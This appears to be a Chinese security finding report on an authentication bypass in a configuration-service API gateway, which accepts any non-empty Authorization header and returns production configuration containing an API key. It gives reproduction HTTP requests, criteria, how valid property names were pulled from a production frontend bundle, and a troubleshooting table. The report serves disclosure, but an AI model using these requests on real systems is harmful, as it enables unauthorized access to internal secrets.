# abreconta 配置服务 Authorization 存在性校验绕过

## 复现
```
# ① 缺失头：网关把 Authorization 列为必填参数
GET /api/configurador/v1/configuracoes HTTP/1.1
Host: <HOST>
→ HTTP/1.1 400
{"message":"Missing required request parameters: [Authorization, property]"}

# ② 任意非空值：直接回生产配置
GET /api/configurador/v1/configuracoes?property=nc2-omnichannel-chaves-gerais HTTP/1.1
Host: <HOST>
Authorization: x
→ HTTP/1.1 200
{"pageSize":15,"quantidadeDiasConsultarProposta":15,"apK":"<REDACTED>", ...}

# ③ 值不校验的对照
Authorization: Bearer test
Authorization: Basic abc
Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJ4In0.
→ 均 200，逐字段相同

# ④ 路由已注册
OPTIONS /api/configurador/v1/configuracoes → 200 {}
```

## 判据
1. 不带 Authorization → 400 且报错文本明确把 Authorization 与 property 并列为缺失参数（说明是 APIGW request validation，不是业务鉴权）；
2. 任意非空 Authorization → 200 且正文是真实配置 JSON（含 apK / pageSize 等业务字段）；
3. 换多种无效凭据结果完全一致 → 只判存在性。

## property 枚举来源
生产 MFE bundle：`apiQuickConfigUrl='https://<HOST>/api/configurador/v1/configuracoes?property'`，
`endPointQuickConfig*='nc2-omnichannel-chaves-gerais'` 等 4 个真实值。构建变更后需重新提取。

## 影响
未授权读取内部配置与 API 密钥（可用于后续调用内部接口）；未取得客户数据，定中危。

## 失败排查
| 现象 | 原因 |
|---|---|
| 任意头仍 401/403 | 该实例已改为真实 JWT 验签 |
| 400 报错不含 Authorization | 不是同一 APIGW 校验层 |
| 404 | property 名错误或路由版本变更 |
| 拿到代理页 | 缺 --noproxy '*' |